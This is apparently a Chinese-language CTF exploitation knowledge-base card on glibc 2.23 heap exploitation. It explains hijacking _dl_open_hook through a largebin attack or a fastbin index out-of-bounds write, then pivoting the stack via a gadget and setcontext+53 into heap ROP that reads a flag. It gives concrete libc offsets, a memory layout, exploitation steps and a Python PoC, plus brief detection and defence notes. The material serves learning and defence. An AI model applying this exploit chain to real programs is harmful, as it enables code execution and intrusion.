---
id: binary-pwn-heap-dl-open-hook-double-deref-setcontext-pivot
title: glibc 2.23 _dl_open_hook 劫持控制流：malloc/free 出错时调用 **_dl_open_hook，借 mov rdi,rax; call [rax+0x20] gadget 转 setcontext 迁栈到堆上 ROP
type: scenario
domain: binary
path: binary/pwn/heap
technique: dl-open-hook-double-deref-malloc-error-setcontext-pivot
tags:
- binary
- pwn
- heap
- glibc-2.23
- dl-open-hook
- hook
- setcontext
- stack-pivot
- fsop
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-15'
updated: '2026-12-16'
verification:
  verified_by: V1316
  verified_at: '2026-12-16T00:23:25+08:00'
  notes: 已对照原文核对：_dl_open_hook 执行 **_dl_open_hook 的二级解引用、gadget libc+0x6D98A (mov rdi,rax; call [rax+0x20])、setcontext+53 原文偏移 293749、P+0xa0/P+0xa8 布局与 EXP2/EXP3 一致；通过 add(0x20) 或 delete 两次制造 malloc/free 错误触发也与原文一致。glibc 2.23 为原文测试环境，未 set-versions。
url: /docs/binary/pwn/heap/binary-pwn-heap-dl-open-hook-double-deref-setcontext-pivot/
draft: false
kb_aliases:
- _dl_open_hook 劫持
- '**_dl_open_hook'
- _dl_open_hook 二级解引用
- malloc 出错触发 _dl_open_hook
- mov rdi,rax call [rax+0x20]
- _dl_open_hook setcontext 栈迁移
---

## 一句话结论

glibc 2.23 里除 `__free_hook` 外还有可劫持的 `_dl_open_hook`：它在 malloc/free 出错时被调用，但执行的是 `**_dl_open_hook`（二级解引用）而不是 `*__free_hook`。把 `_dl_open_hook` 改成指向可控堆/mmap 地址 `P`（largebin attack 正好写堆地址；或用放大 `global_max_fast` 后的 fastbin_index 越界写把已知 mmap 地址写进去），在 `P` 放 `mov rdi,rax; call qword ptr [rax+0x20]` gadget（此时 `rax = *_dl_open_hook = P`）、`P+0x20` 放 setcontext+53、`P+0xa0` 放新 rsp、`P+0xa8` 放 `ret`，制造一次 malloc/free 错误即可把栈迁到堆上执行 ROP。

## 原理

- **`_dl_open_hook` 与 `__free_hook` 的差别**：`__free_hook` 是普通函数指针，触发时执行 `*__free_hook`；`_dl_open_hook` 是「指向结构体的指针」，触发时执行 `**_dl_open_hook`——先从 hook 变量取到地址 `P`，再从 `[P]` 取函数地址调用。触发条件是 malloc 或 free 出错时（glibc 错误处理路径）。
- **为什么写原语天然匹配**：`largebin attack` 每次插入只把一个 victim chunk 的堆地址写到目标，正好等价于「把 `_dl_open_hook` 设成某个可控堆块地址 P」；而 `unsorted bin attack` 放大 `global_max_fast` 后的 `fastbin_index` 越界写也能把（已知的）堆/mmap 块地址写到 `_dl_open_hook`。
- **gadget 选择**：进入被调函数时 `rax = *_dl_open_hook = P`（堆地址）。选取 `mov rdi, rax; call qword ptr [rax+0x20]`（原文 libc 偏移 0x6D98A）：`rdi = P`，随即调用 `[P+0x20]`；把 `[P+0x20]` 写成 setcontext+53（libc 偏移 293749 = 0x47B75，`mov rsp,[rdi+0xa0]; ...` 那段）。setcontext 从 `[rdi+0xa0]`（即 P+0xa0）取新 `rsp`，把 `[rdi+0xa8]` push 后 `ret` 到它，因此 `P+0xa8` 需要是一个 `ret` 垫片（原文 libc+0x937）或首 gadget；随后执行 `P+0xb0` 起的 ROP。
- **为什么用 P 本身当 setcontext 参数**：gadget 把 `rax`（P）传成 `rdi`，省去在 libc 数据区找单参数 pivot；P 是可控块，任意偏移都能预置。
- **触发方式**：布置完后执行会触发 malloc/free 错误检测的操作（原文例：损坏后的 `free`/`malloc`），进入错误处理路径后走到 `_dl_open_hook`，跳转链生效。
- **前置原语**：需要先拿到 libc 基址（原文在改 `stdout` 泄漏之后），并具备写堆地址原语（largebin attack 或 fastbin_index 越界写）。

## 触发条件

- glibc 2.23（存在 `_dl_open_hook` 且该错误路径会调用它）的堆题；可控堆或 mmap 区域能布置 gadget/setcontext/fake ucontext。
- 已掌握 libc 基址，并具备写目标指针的原语（largebin attack 写堆地址，或 global_max_fast 放大后 fastbin_index 越界写）。
- 能在触发时让 malloc/free 走入错误处理（例如破坏 chunk 链使 `free`/`malloc` 检测报错）。

## 利用步骤

1. 泄 libc_base；确定 `_dl_open_hook` 地址（原文用改 `stdout` 指针的 fastbin 越界写泄漏）。
2. 准备可控块 P（如为让 largebin attack 目标正好落在 P，可提前编辑其内容）：
   - `P+0x00` = `libc_base + 0x6D98A`（`mov rdi, rax; call [rax+0x20]`）；
   - `P+0x20` = `libc_base + 0x47B75`（setcontext 的 `mov rsp,[rdi+0xa0]...` gadget，原文 `libc_base+293749`）；
   - `P+0xa0` = 新栈顶（P+0xb0 等可控区）；
   - `P+0xa8` = `libc_base + 0x937`（`ret`）；
   - `P+0xb0` 起放 open/read/write ROP。
3. 把 P 写入 `_dl_open_hook`：
   - 方式 A（largebin attack）：让该次 largebin attack 的 victim 块地址就是 P，目标低 2 字节改成 `_dl_open_hook` 对应地址（原文 `edit(0x2018, p16(0x62d0))` 后 `add(0x510)` 触发）；
   - 方式 B（fastbin_index 越界写）：在 `global_max_fast` 已被 unsorted bin attack 放大后，选尺寸使 fastbinsY 索引越界落到 `_dl_open_hook`，free 对应 chunk 写入已知 mmap 地址（原文 `edit(0x2008, p64(0x8f91)); delete(0x2010)` 把 mmap+0x2000 写入 `_dl_open_hook`，并在 0x2000 起布好同一套布局）。
4. 触发 malloc/free 错误：原文方式 A 最后 `delete(0x2b20)` 两次；方式 B 最后 `add(0x20)` 触发 malloc 错误，再向 ROP 的 read 送入 `./flag\0`。
5. `**_dl_open_hook` → gadget → setcontext → ROP 执行（open/read/write 读 flag）。

## PoC

```python
# 布局（以 largebin attack 把 P=heap+0x2600 写入 _dl_open_hook 的方式为例）
edit(0x2600, p64(libc_base + 0x6D98A))     # mov rdi, rax ; call qword ptr [rax+0x20]
edit(0x2620, p64(libc_base + 293749))      # setcontext+53: mov rsp,[rdi+0xa0]; ...; ret
edit(0x26a0, p64(heap_base + 0x26b0))      # [P+0xa0] = new rsp
edit(0x26a8, p64(libc_base + 0x937))       # [P+0xa8] = ret pad
edit(0x26b0, rop)                          # pop rax/rdi/rsi/rdx + syscall open/read/write
# 触发：破坏堆后 free 报错进入 _dl_open_hook
delete(0x2b20)
delete(0x2b20)
```

```text
# 原文化简机理（符号偏移随 libc 而变）
_dl_open_hook -> P(堆/mmap)
[P]     = libc + 0x6D98A   ; mov rdi, rax ; call [rax+0x20]  (rax = P)
[P+0x20]= setcontext+53    ; mov rsp,[rdi+0xa0]; ...; push [rdi+0xa8]; ret
[P+0xa0]= P+0xb0           ; rsp
[P+0xa8]= ret
[P+0xb0]= ROP
```

## 变体与关联

- 写原语：`largebin attack` 的一次堆地址写见 [[binary-pwn-heap-largebin-attack-version-diff-smaller-insert-bypass]] 等；`global_max_fast` 放大 + fastbin_index 越界写见 [[binary-pwn-heap-house-of-corrosion-fastbiny-oob-io-list-all-null-fp]]。
- setcontext 迁栈思路的同族卡：[[binary-pwn-heap-freehook-setcontext61-bridge-orw]]、[[binary-pwn-heap-latest-chunk-only-tcache-perthread-setcontext-orw]]。
- 同一文章里用同一写原语打 `_IO_list_all`（FSOP）与 `__free_hook` 的链，见本批相关卡片。
- 边界：glibc 版本中 `_dl_open_hook` 被移除/错误路径不再调用时失效；无法制造 malloc/free 错误则触发不了；无 libc 基址或写原语时不可用。

## 检测与防御

- 检测：`_dl_open_hook` 由 NULL 变为指向堆/mmap 的地址；堆上出现 libc gadget 地址（如 `mov rdi,rax; call [rax+0x20]` 与 setcontext 偏移连续布局）；`malloc_printerr`/`free()` 报错后控制流跳到 libc 中段（setcontext 而非 abort）。
- 防御：升级到已移除/不触发该 hook 的 glibc；加强堆完整性与错误处理；对 libc 全局 hook 区的异常写入做监控（只读化/审计）。
